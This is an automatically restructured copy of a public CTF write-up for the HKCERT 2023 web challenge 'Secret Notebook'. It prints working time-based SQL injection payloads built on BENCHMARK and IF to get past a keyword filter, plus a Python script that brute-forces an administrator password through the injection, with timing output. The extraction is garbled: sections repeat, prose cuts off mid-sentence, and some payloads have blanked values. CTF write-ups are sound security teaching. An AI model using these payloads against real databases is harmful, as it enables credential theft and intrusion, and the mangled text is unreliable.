# Secret Notebook

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-98D651CEA84A963D`
> Repository: siunam321/CTF-Writeups
> Original path: HKCERT-CTF-2023/web/Secret-Notebook/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2023/web/Secret-Notebook/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** HKCERT CTF 2023
**Difficulty:** 

## Description

24 solves / 350 points Author: viky Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

24 solves / 350 points Author: viky Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for Secret Notebook and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Found Raw SQL Query
- Time-based SQL Injection

## Tools

burpsuite, python, file, docker

## Phases

### enumeration: Enumeration

Home page: When we're not authenticated, we're redirected to route /index. In here, we can login and signup to an account. Let's try to register a new one! When we clicked the "Signup" button, it'll send a POST request to route /signup with JSON body data. After signing up, we can click the "Login" button to login: Burp Suite HTTP history: When we clicked the "Login" button, it'll send a POST request to route /login with JSON body data. Then, it'll redirect us to route /homewith cookie token=. W

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/web/Secret-Notebook)-[2023.11.13|20:37:41(HKT)]
└> echo -n 'c2l1bmFtOnBhc3N3b3Jk' | base64 -d
siunam:password
```

**Expected:** [...]
CONFIG = {
    'user': 'root',
    'password': 's2rYMCv3g2Gk',
    'host': 'db',
    'port': '3306',
    'database': 'notebook'
}

def getConnector():
    while(True):
        try:
            global CONFIG
            connection = mysql.connector.connect(**CONFIG)
            return connection
        except Exception as e:
            print(f'Failed with reason: {e}')
            print(f'Retrying in 5 second')
            time.sleep(5)

def init():
    connector = getConnector()
    cursor = connector.cursor()
    digits = string.digits
    password = ''.join(secrets.choice(digits) for i in range(16))
    cursor.execute(f"INSERT INTO users (username, password, publicnote, secretnote) VALUES ('{'Administrator'}','{password}','{'Welcome! I am admin and I hope you are having fun.'}', '{os.environ['FLAG']}') ON DUPLICATE KEY UPDATE password = <REDACTED_SECRET>';")
    connector.commit()
    cursor.close()
    connector.close()
[...]

**Fallback:** if we want: Nothing weird, it just store our username and password in the cookie.

### enumeration: Enumeration (command 2)

Home page: When we're not authenticated, we're redirected to route /index. In here, we can login and signup to an account. Let's try to register a new one! When we clicked the "Signup" button, it'll send a POST request to route /signup with JSON body data. After signing up, we can click the "Login" button to login: Burp Suite HTTP history: When we clicked the "Login" button, it'll send a POST request to route /login with JSON body data. Then, it'll redirect us to route /homewith cookie token=. W

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/web/Secret-Notebook)-[2023.11.13|20:48:20(HKT)]
└> file secret-notebook_7b1907aba402ecdb7ac74b14972cf0a0.zip
secret-notebook_7b1907aba402ecdb7ac74b14972cf0a0.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/web/Secret-Notebook)-[2023.11.13|20:48:23(HKT)]
└> unzip secret-notebook_7b1907aba402ecdb7ac74b14972cf0a0.zip
Archive:  secret-notebook_7b1907aba402ecdb7ac74b14972cf0a0.zip
   creating: db/
  inflating: db/init.sql
  inflating: db/Dockerfile
   creating: app/
  inflating: app/app.py
 extracting: app/requirements.txt
   creating: app/static/
  inflating: app/static/index.html
  inflating: app/static/home.html
  inflating: app/Dockerfile
  inflating: docker-compose.yml
```

**Expected:** [...]
CONFIG = {
    'user': 'root',
    'password': 's2rYMCv3g2Gk',
    'host': 'db',
    'port': '3306',
    'database': 'notebook'
}

def getConnector():
    while(True):
        try:
            global CONFIG
            connection = mysql.connector.connect(**CONFIG)
            return connection
        except Exception as e:
            print(f'Failed with reason: {e}')
            print(f'Retrying in 5 second')
            time.sleep(5)

def init():
    connector = getConnector()
    cursor = connector.cursor()
    digits = string.digits
    password = ''.join(secrets.choice(digits) for i in range(16))
    cursor.execute(f"INSERT INTO users (username, password, publicnote, secretnote) VALUES ('{'Administrator'}','{password}','{'Welcome! I am admin and I hope you are having fun.'}', '{os.environ['FLAG']}') ON DUPLICATE KEY UPDATE password = <REDACTED_SECRET>';")
    connector.commit()
    cursor.close()
    connector.close()
[...]

**Fallback:** if we want: Nothing weird, it just store our username and password in the cookie.

### analysis: Found Raw SQL Query

In route /note, there's a SQL injection vulnerability in retrieving public notes! When a GET request is sent to /note with GET parameter noteType=public, it'll call function doGetPublicNotes(), with argument column (GET parameter column) and ascending (GET parameter ascending). In function doGetPublicNotes(), it's using raw SQL query to retrieve the public note! However, the only thing we can only control is column. As when the ascending's value is not ASC, it'll just use DESC. Moreover, the col

```python
def isInputValid(untrustedInput: str) -> bool:
    if "'" in untrustedInput \
        or "\"" in untrustedInput \
        or ";"  in untrustedInput \
        or "/"  in untrustedInput \
        or "*"  in untrustedInput \
        or "-"  in untrustedInput \
        or "#"  in untrustedInput \
        or "select"  in untrustedInput.lower() \
        or "insert"  in untrustedInput.lower() \
        or "update"  in untrustedInput.lower() \
        or "delete"  in untrustedInput.lower() \
        or "where"  in untrustedInput.lower() \
        or "union"  in untrustedInput.lower() \
        or "sleep"  in untrustedInput.lower() \
        or "secretnote"  in untrustedInput.lower() :
        return False
    return True
```

**Expected:** [...]
@app.route('/note',methods=['GET','POST'])
def note():
    token = <REDACTED_SECRET>'token')
    username = auth(token)
    if(username == None):
        return 'Forbidden',403
    if request.method == 'GET':
        noteType = request.args.get('noteType')
        column = request.args.get("column")
        ascending = request.args.get("ascending")
        results = None
        if noteType == 'secret':
            results = doGetSecretNote(username)
        if noteType == 'public':
            results = doGetPublicNotes(column, ascending)
        return json.dumps({'content': results})
    if request.method == 'POST' and request.json:
        params = request.get_json()
        content = params['content']
        try:
            doUpdatePublicNotes(content,username)
            return 'OK',200
        except Exception as e:
            return f'Internal Error {e}',500

    return 'Bad Request',400
[...]
...
[...]
def doGetPublicNotes(column, ascending):
    connector = getConnector()
    cursor = connector.cursor()
    if column and not isInputValid(column):
        abort(403)
    if ascending  != "ASC":
        ascending = "DESC"
    cursor.execute(f"SELECT username, pu

### exploitation: Time-based SQL Injection

After some digging, I found that we can leverage time-based SQL injection! Although the SLEEP() function keyword is filtered, function BRENCHMARK() is NOT! According to PayloadsAllTheThings, we can use the following payload to determine the injection is success or not: In MySQL, the BENCHMARK() function executes the expression _expr_ repeatedly _count_ times. It may be used to time how quickly MySQL processes the expression. The result value is 0, or NULL for inappropriate arguments such as a NU

Documented artifact:
BENCHMARK(,)
BENCHMARK(40000000,SHA1(1337))

### exploitation: Exploitation

But wait. How can we determine something is true or false? In PayloadsAllTheThings, we can also see how we can use conditional statements to determine something is true or false: But hold up... It's using keyword SELECT... Which will be filtered in our case... Hmm... Maybe we can bypass the SELECT keyword? Upon researching, I found this PDF for a conference back in 2010, and it talked about how to bypass the SELECT keyword: Holy moly... This bypass is hard to understand...

Documented artifact:
?id=1 AND IF(ASCII(SUBSTRING((SELECT USER()),1,1)))>=100,1, BENCHMARK(2000000,MD5(NOW()))) --

### exploitation: Exploiting Conditional Time-based SQL Injection

After fumbling around, I found that we can just use conditional statements without SELECT clause: In here, we can use the IF() function to determine something is true or false. If it's true, execute the computational expensive expression, else, just return 0. But wait, should we even brute force Administrator's secret note?? After looking at the source code carefully, I found that Administrator's password is just 16-digit long: That being said, it's easier to brute force the password! To do so,

Documented artifact:
IF(,,)
IF(1=1,BENCHMARK(50000,SHA1(1337)),0)
IF(1=2,BENCHMARK(50000,SHA1(1337)),0)

**Expected:** [...]
password = ''.join(secrets.choice(digits) for i in range(16))
[...]
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/web/Secret-Notebook)-[2023.11.13|22:15:00(HKT)]
└> python3 solve.py
[*] Payload: IF(SUBSTR(password,1,1)=0,BENCHMARK(100000,SHA1(1337)),0) | took 7.76973 seconds | digit: 0 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=1,BENCHMARK(100000,SHA1(1337)),0) | took 0.14063 seconds | digit: 1 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=2,BENCHMARK(100000,SHA1(1337)),0) | took 0.18244 seconds | digit: 2 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=3,BENCHMARK(100000,SHA1(1337)),0) | took 0.15231 seconds | digit: 3 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=4,BENCHMARK(100000,SHA1(1337)),0) | took 0.09472 seconds | digit: 4 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=5,BENCHMARK(100000,SHA1(1337)),0) | took 0.09493 seconds | digit: 5 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=6,BENCHMARK(100000,SHA1(1337)),0) | took 0.12526 seconds | digit: 6 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=7,BENCHMARK(100000,SH
...
[*] Payload: IF(SUBSTR(password,1,1)=0,BENCHMARK(100000,SHA1(1337)),0) | took 7.76973 seconds | digit: 0 | position:

### exploitation: Exploiting Conditional Time-based SQL Injection (command 2)

After fumbling around, I found that we can just use conditional statements without SELECT clause: In here, we can use the IF() function to determine something is true or false. If it's true, execute the computational expensive expression, else, just return 0. But wait, should we even brute force Administrator's secret note?? After looking at the source code carefully, I found that Administrator's password is just 16-digit long: That being said, it's easier to brute force the password! To do so,

Documented artifact:
IF(SUBSTR(password,,1)=,BENCHMARK(50000,SHA1(1337)),0)
IF(SUBSTR(password,1,1)=0,BENCHMARK(50000,SHA1(1337)),0)
IF(SUBSTR(password,1,1)=1,BENCHMARK(50000,SHA1(1337)),0)
IF(SUBSTR(password,1,1)=2,BENCHMARK(50000,SHA1(1337)),0)
...

**Expected:** [...]
password = ''.join(secrets.choice(digits) for i in range(16))
[...]
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/web/Secret-Notebook)-[2023.11.13|22:15:00(HKT)]
└> python3 solve.py
[*] Payload: IF(SUBSTR(password,1,1)=0,BENCHMARK(100000,SHA1(1337)),0) | took 7.76973 seconds | digit: 0 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=1,BENCHMARK(100000,SHA1(1337)),0) | took 0.14063 seconds | digit: 1 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=2,BENCHMARK(100000,SHA1(1337)),0) | took 0.18244 seconds | digit: 2 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=3,BENCHMARK(100000,SHA1(1337)),0) | took 0.15231 seconds | digit: 3 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=4,BENCHMARK(100000,SHA1(1337)),0) | took 0.09472 seconds | digit: 4 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=5,BENCHMARK(100000,SHA1(1337)),0) | took 0.09493 seconds | digit: 5 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=6,BENCHMARK(100000,SHA1(1337)),0) | took 0.12526 seconds | digit: 6 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=7,BENCHMARK(100000,SH
...
[*] Payload: IF(SUBSTR(password,1,1)=0,BENCHMARK(100000,SHA1(1337)),0) | took 7.76973 seconds | digit: 0 | position:

### exploitation: Exploiting Conditional Time-based SQL Injection (command 3)

After fumbling around, I found that we can just use conditional statements without SELECT clause: In here, we can use the IF() function to determine something is true or false. If it's true, execute the computational expensive expression, else, just return 0. But wait, should we even brute force Administrator's secret note?? After looking at the source code carefully, I found that Administrator's password is just 16-digit long: That being said, it's easier to brute force the password! To do so,

```python
#!/usr/bin/env python3
import requests
import string
from time import time

CHARACTER_SET = string.digits

def bruteForce(URL, token):
    cookie = {'token': token}
    position = 1
    while True:
        for digit in CHARACTER_SET:
            if position >= 17:
                exit(0)

            # digit 0 always get executed, don't know why
            payload = f'IF(SUBSTR(password,{position},1)={digit},BENCHMARK(100000,SHA1(1337)),0)'

            startTime = time()
            reponse = requests.get(f'{URL}{payload}', cookies=cookie)
            endTime = time()
            totalTime = endTime - startTime

            output = f'[*] Payload: {payload} | took {totalTime:.5f} seconds | digit: {digit} | position: {position}'
            print(output)

            isLastDigit = True if digit == CHARACTER_SET[-1] else False
            if isLastDigit:
                position += 1
                print('-' * len(output))
                break

if __name__ == '__main__':
    URL = 'http://chal-a.hkcert23.pwnable.hk:28107/note?noteType=public&column='
    token = <REDACTED_SECRET>'

    bruteForce(URL, token)
```

**Expected:** [...]
password = ''.join(secrets.choice(digits) for i in range(16))
[...]
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/web/Secret-Notebook)-[2023.11.13|22:15:00(HKT)]
└> python3 solve.py
[*] Payload: IF(SUBSTR(password,1,1)=0,BENCHMARK(100000,SHA1(1337)),0) | took 7.76973 seconds | digit: 0 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=1,BENCHMARK(100000,SHA1(1337)),0) | took 0.14063 seconds | digit: 1 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=2,BENCHMARK(100000,SHA1(1337)),0) | took 0.18244 seconds | digit: 2 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=3,BENCHMARK(100000,SHA1(1337)),0) | took 0.15231 seconds | digit: 3 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=4,BENCHMARK(100000,SHA1(1337)),0) | took 0.09472 seconds | digit: 4 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=5,BENCHMARK(100000,SHA1(1337)),0) | took 0.09493 seconds | digit: 5 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=6,BENCHMARK(100000,SHA1(1337)),0) | took 0.12526 seconds | digit: 6 | position: 1
[*] Payload: IF(SUBSTR(password,1,1)=7,BENCHMARK(100000,SH
...
[*] Payload: IF(SUBSTR(password,1,1)=0,BENCHMARK(100000,SHA1(1337)),0) | took 7.76973 seconds | digit: 0 | position:

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKCERT-CTF-2023/web/Secret-Notebook/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2023/web/Secret-Notebook/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
